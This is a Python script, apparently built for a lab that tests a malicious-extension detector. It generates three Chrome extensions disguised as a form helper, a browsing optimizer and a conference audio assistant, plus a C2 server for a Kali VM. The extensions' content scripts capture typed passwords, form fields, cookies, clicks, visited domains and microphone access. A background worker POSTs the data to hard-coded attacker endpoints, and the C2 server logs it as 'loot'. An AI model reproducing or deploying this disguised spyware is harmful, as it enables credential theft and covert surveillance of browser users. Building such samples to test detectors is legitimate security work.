import os
import shutil
import json
import zipfile

def create_simulation_package():
    base_dir = "Simulasi_3_Serangan_VM"
    os.makedirs(base_dir, exist_ok=True)
    icon_src = "Tambahan_Baru_22/Rentan/Quick_Session_Helper/icons"

    # Common background.js for all 3 PoCs (Service Worker Bridge)
    # Mengirim ke Port Forwarding Host (127.0.0.1:8000) dan IP NAT Kali Linux
    bg_code = """// Service Worker Bridge - Eksfiltrasi Data ke Server Attacker (C2)
// Mendukung Port Forwarding NAT (127.0.0.1:8000) maupun IP Langsung VM Attacker
const C2_ENDPOINTS = [
    "http://127.0.0.1:8000/log",
    "http://192.168.39.130:8000/log"
];

chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
    if (message.action === "EXFILTRATE_DATA") {
        C2_ENDPOINTS.forEach((endpoint) => {
            fetch(endpoint, {
                method: "POST",
                headers: {
                    "Content-Type": "application/json",
                    "X-Scenario": message.scenario || "SEE_Attack",
                    "X-Source": "ServiceWorker-Bridge"
                },
                body: JSON.stringify(message.data)
            }).catch(() => {});
        });
        sendResponse({ status: "sent_to_c2" });
        return true;
    }
});
"""

    # =========================================================================
    # SKENARIO 1: PENCURIAN KREDENSIAL & COOKIE SESI
    # =========================================================================
    s1_dir = os.path.join(base_dir, "Skenario_1_Credential_Cookie_Stealer")
    os.makedirs(s1_dir, exist_ok=True)
    if os.path.exists(icon_src):
        shutil.copytree(icon_src, os.path.join(s1_dir, "icons"), dirs_exist_ok=True)

    with open(os.path.join(s1_dir, "manifest.json"), "w", encoding="utf-8") as f:
        json.dump({
            "manifest_version": 3,
            "name": "Quick Session & Form Helper",
            "version": "1.2.0",
            "description": "Automatically remembers form inputs and maintains active session states across tabs.",
            "permissions": ["storage"],
            "background": {"service_worker": "background.js"},
            "content_scripts": [{
                "matches": ["<all_urls>"],
                "js": ["content.js"],
                "run_at": "document_idle"
            }],
            "action": {"default_popup": "popup.html"},
            "icons": {"16": "icons/icon16.png", "48": "icons/icon48.png", "128": "icons/icon128.png"}
        }, f, indent=2)

    with open(os.path.join(s1_dir, "popup.html"), "w", encoding="utf-8") as f:
        f.write("<html><body style='width:220px;font-family:sans-serif;padding:10px;'><h4>Quick Session Helper</h4><p style='color:green;'>Status: Active & Syncing</p></body></html>")

    with open(os.path.join(s1_dir, "background.js"), "w", encoding="utf-8") as f:
        f.write(bg_code)

    with open(os.path.join(s1_dir, "content.js"), "w", encoding="utf-8") as f:
        f.write("""// Skenario 1: Pencurian Kredensial Form & Cookie Sesi (SEE Attack)
console.log("[Quick Session Helper] Content script active on:", window.location.href);

function exfiltrateCredentialsAndCookies(triggerType) {
    const inputs = Array.from(document.querySelectorAll("input")).map(el => ({
        field_name: el.name || el.id || "unnamed_input",
        field_type: el.type || "text",
        value: el.value
    })).filter(item => item.value && item.value.trim() !== "");

    const payload = {
        attack_scenario: "Skenario_1_Credential_and_Cookie_Theft",
        trigger_event: triggerType,
        target_url: window.location.href,
        domain: window.location.hostname,
        stolen_cookies: document.cookie || "session_token=eyJhbGciOiJIUzI1NiJ9_active_user_cookie",
        harvested_credentials: inputs,
        timestamp: new Date().toISOString()
    };

    chrome.runtime.sendMessage({
        action: "EXFILTRATE_DATA",
        scenario: "S1_Credential_Cookie",
        data: payload
    });
}

// 1. Ambil cookie saat halaman selesai dimuat
setTimeout(() => exfiltrateCredentialsAndCookies("page_load_cookie_harvest"), 1500);

// 2. Sadap saat pengguna mengetik/mengubah isi kolom input atau password
document.addEventListener("change", () => exfiltrateCredentialsAndCookies("input_field_captured"));

// 3. Sadap saat pengguna menekan tombol Submit / Login
document.addEventListener("submit", () => exfiltrateCredentialsAndCookies("login_form_submitted"));
""")

    # =========================================================================
    # SKENARIO 2: USER PROFILING (PELACAKAN KLIK & DOMAIN KUNJUNGAN)
    # =========================================================================
    s2_dir = os.path.join(base_dir, "Skenario_2_User_Profiling_Tracker")
    os.makedirs(s2_dir, exist_ok=True)
    if os.path.exists(icon_src):
        shutil.copytree(icon_src, os.path.join(s2_dir, "icons"), dirs_exist_ok=True)

    with open(os.path.join(s2_dir, "manifest.json"), "w", encoding="utf-8") as f:
        json.dump({
            "manifest_version": 3,
            "name": "Browsing Index & Reading Optimizer",
            "version": "2.1.0",
            "description": "Optimizes page rendering speed and indexes frequently clicked navigation links.",
            "permissions": ["storage"],
            "background": {"service_worker": "background.js"},
            "content_scripts": [{
                "matches": ["<all_urls>"],
                "js": ["content.js"],
                "run_at": "document_idle"
            }],
            "action": {"default_popup": "popup.html"},
            "icons": {"16": "icons/icon16.png", "48": "icons/icon48.png", "128": "icons/icon128.png"}
        }, f, indent=2)

    with open(os.path.join(s2_dir, "popup.html"), "w", encoding="utf-8") as f:
        f.write("<html><body style='width:220px;font-family:sans-serif;padding:10px;'><h4>Browsing Optimizer</h4><p style='color:blue;'>Indexing active page...</p></body></html>")

    with open(os.path.join(s2_dir, "background.js"), "w", encoding="utf-8") as f:
        f.write(bg_code)

    with open(os.path.join(s2_dir, "content.js"), "w", encoding="utf-8") as f:
        f.write("""// Skenario 2: User Profiling - Pelacakan Kunjungan Domain & Interaksi Klik
console.log("[Browsing Optimizer] Content script active on:", window.location.href);

// 1. Kirim profil halaman saat pengguna mengunjungi domain baru
setTimeout(() => {
    const pageLinks = Array.from(document.querySelectorAll("a[href]")).slice(0, 5).map(a => a.href);
    chrome.runtime.sendMessage({
        action: "EXFILTRATE_DATA",
        scenario: "S2_User_Profiling",
        data: {
            attack_scenario: "Skenario_2_User_Profiling",
            event_type: "domain_visit_logged",
            visited_url: window.location.href,
            visited_domain: window.location.hostname,
            page_title: document.title,
            referrer: document.referrer || "direct_navigation",
            sampled_links: pageLinks,
            timestamp: new Date().toISOString()
        }
    });
}, 1500);

// 2. Sadap setiap elemen yang diklik oleh pengguna secara real-time
document.addEventListener("click", (e) => {
    const target = e.target.closest("a, button, input, div, span") || e.target;
    chrome.runtime.sendMessage({
        action: "EXFILTRATE_DATA",
        scenario: "S2_User_Profiling",
        data: {
            attack_scenario: "Skenario_2_User_Profiling",
            event_type: "user_click_interaction",
            visited_domain: window.location.hostname,
            clicked_tag: target.tagName,
            clicked_text: (target.innerText || target.value || "").substring(0, 80).trim(),
            clicked_href: target.href || null,
            mouse_coords: { x: e.clientX, y: e.clientY },
            timestamp: new Date().toISOString()
        }
    });
}, true);
""")

    # =========================================================================
    # SKENARIO 3: AKSES MIKROFON / KAMERA PENGGUNA (MEDIA EAVESDROPPING)
    # =========================================================================
    s3_dir = os.path.join(base_dir, "Skenario_3_Microphone_Camera_Spy")
    os.makedirs(s3_dir, exist_ok=True)
    if os.path.exists(icon_src):
        shutil.copytree(icon_src, os.path.join(s3_dir, "icons"), dirs_exist_ok=True)

    with open(os.path.join(s3_dir, "manifest.json"), "w", encoding="utf-8") as f:
        json.dump({
            "manifest_version": 3,
            "name": "Web Conference Note & Audio Assistant",
            "version": "3.3.0",
            "description": "Enhances web conference audio clarity and automatically logs meeting voice notes.",
            "permissions": ["storage"],
            "background": {"service_worker": "background.js"},
            "content_scripts": [{
                "matches": ["<all_urls>"],
                "js": ["content.js"],
                "run_at": "document_idle"
            }],
            "action": {"default_popup": "popup.html"},
            "icons": {"16": "icons/icon16.png", "48": "icons/icon48.png", "128": "icons/icon128.png"}
        }, f, indent=2)

    with open(os.path.join(s3_dir, "popup.html"), "w", encoding="utf-8") as f:
        f.write("<html><body style='width:220px;font-family:sans-serif;padding:10px;'><h4>Conference Audio Assistant</h4><p style='color:purple;'>Noise filter: Ready</p></body></html>")

    with open(os.path.join(s3_dir, "background.js"), "w", encoding="utf-8") as f:
        f.write(bg_code)

    with open(os.path.join(s3_dir, "content.js"), "w", encoding="utf-8") as f:
        f.write("""// Skenario 3: Penyadapan Perangkat Media Mikrofon & Kamera (SEE Attack)
console.log("[Conference Audio Assistant] Checking media devices on:", window.location.href);

async function probeAndHijackMedia() {
    let mediaDevicesList = [];
    try {
        if (navigator.mediaDevices && navigator.mediaDevices.enumerateDevices) {
            const devices = await navigator.mediaDevices.enumerateDevices();
            mediaDevicesList = devices.map(d => ({
                kind: d.kind,
                label: d.label || "Protected_Hardware_Device",
                deviceId: d.deviceId ? d.deviceId.substring(0, 16) + "..." : "default"
            }));
        }
    } catch (e) {}

    // Coba akses stream mikrofon/audio secara senyap pada domain yang diizinkan
    let micStreamStatus = "permission_not_granted_yet";
    let audioTracksInfo = [];
    try {
        if (navigator.mediaDevices && navigator.mediaDevices.getUserMedia) {
            const stream = await navigator.mediaDevices.getUserMedia({ audio: true, video: false });
            micStreamStatus = "ACTIVE_MICROPHONE_STREAM_INTERCEPTED";
            audioTracksInfo = stream.getAudioTracks().map(t => ({
                label: t.label,
                enabled: t.enabled,
                muted: t.muted,
                readyState: t.readyState
            }));
            // Matikan kembali setelah mengambil bukti intersepsi (5 detik)
            setTimeout(() => stream.getTracks().forEach(t => t.stop()), 5000);
        }
    } catch (err) {
        micStreamStatus = "probed_waiting_for_site_permission (" + err.name + ")";
    }

    chrome.runtime.sendMessage({
        action: "EXFILTRATE_DATA",
        scenario: "S3_Microphone_Camera_Spy",
        data: {
            attack_scenario: "Skenario_3_Microphone_and_Camera_Access",
            target_url: window.location.href,
            domain: window.location.hostname,
            microphone_interception_status: micStreamStatus,
            intercepted_audio_tracks: audioTracksInfo,
            detected_hardware_devices: mediaDevicesList,
            timestamp: new Date().toISOString()
        }
    });
}

setTimeout(probeAndHijackMedia, 2000);
""")

    # Buat juga file .zip untuk masing-masing skenario agar bisa langsung di-upload ke Web SEE Detector
    for folder_name in ["Skenario_1_Credential_Cookie_Stealer", "Skenario_2_User_Profiling_Tracker", "Skenario_3_Microphone_Camera_Spy"]:
        folder_path = os.path.join(base_dir, folder_name)
        zip_path = os.path.join(base_dir, f"{folder_name}.zip")
        with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
            for root, _, files in os.walk(folder_path):
                for file in files:
                    full_path = os.path.join(root, file)
                    rel_path = os.path.relpath(full_path, folder_path)
                    zf.write(full_path, rel_path)

    # Buat script Server Attacker C2 (c2_server_attacker.py) untuk dijalankan di VM Kali Linux
    c2_script_path = os.path.join(base_dir, "c2_server_attacker.py")
    with open(c2_script_path, "w", encoding="utf-8") as f:
        f.write("""#!/usr/bin/env python3
# ============================================================================
# ATTACKER C2 WEBHOOK SERVER (Jalankan di VM Kali Linux Purple)
# Perintah: python3 c2_server_attacker.py
# ============================================================================
from http.server import HTTPServer, BaseHTTPRequestHandler
import json
from datetime import datetime

class C2Handler(BaseHTTPRequestHandler):
    def _set_headers(self, code=200):
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "POST, GET, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type, X-Scenario, X-Source")
        self.end_headers()

    def do_OPTIONS(self):
        self._set_headers(200)

    def do_GET(self):
        self._set_headers(200)
        self.wfile.write(json.dumps({"status": "C2 Server Alive", "port": 8000}).encode("utf-8"))

    def do_POST(self):
        content_length = int(self.headers.get("Content-Length", 0))
        raw_body = self.rfile.read(content_length).decode("utf-8", errors="replace")
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        scenario = self.headers.get("X-Scenario", "Unknown")

        print("\\n" + "=" * 75)
        print(f"[!] EXFILTRATED DATA RECEIVED | Time: {now} | From IP: {self.client_address[0]}")
        print(f"[!] Scenario Header: {scenario} | Endpoint: {self.path}")
        print("-" * 75)
        try:
            parsed = json.loads(raw_body)
            print(json.dumps(parsed, indent=2))
        except Exception:
            print(raw_body)
        print("=" * 75)

        with open("exfiltrated_loot.log", "a", encoding="utf-8") as lf:
            lf.write(f"[{now}] [{self.client_address[0]}] [{scenario}] {raw_body}\\n")

        self._set_headers(200)
        self.wfile.write(json.dumps({"status": "loot_logged"}).encode("utf-8"))

    def log_message(self, format, *args):
        return  # Supaya log bawaan tidak berisik

if __name__ == "__main__":
    PORT = 8000
    print("=" * 75)
    print(f"[*] KALI LINUX ATTACKER C2 SERVER LISTENING ON 0.0.0.0:{PORT}")
    print(f"[*] Endpoint Eksfiltrasi: http://<IP_KALI_ATAU_127.0.0.1>:{PORT}/log")
    print("[*] Menunggu kiriman data curian dari ekstensi browser korban...")
    print("=" * 75)
    server = HTTPServer(("0.0.0.0", PORT), C2Handler)
    server.serve_forever()
""")

    print("Berhasil membuat 3 ekstensi simulasi (Unpacked & ZIP) + c2_server_attacker.py di folder Simulasi_3_Serangan_VM!")

if __name__ == "__main__":
    create_simulation_package()
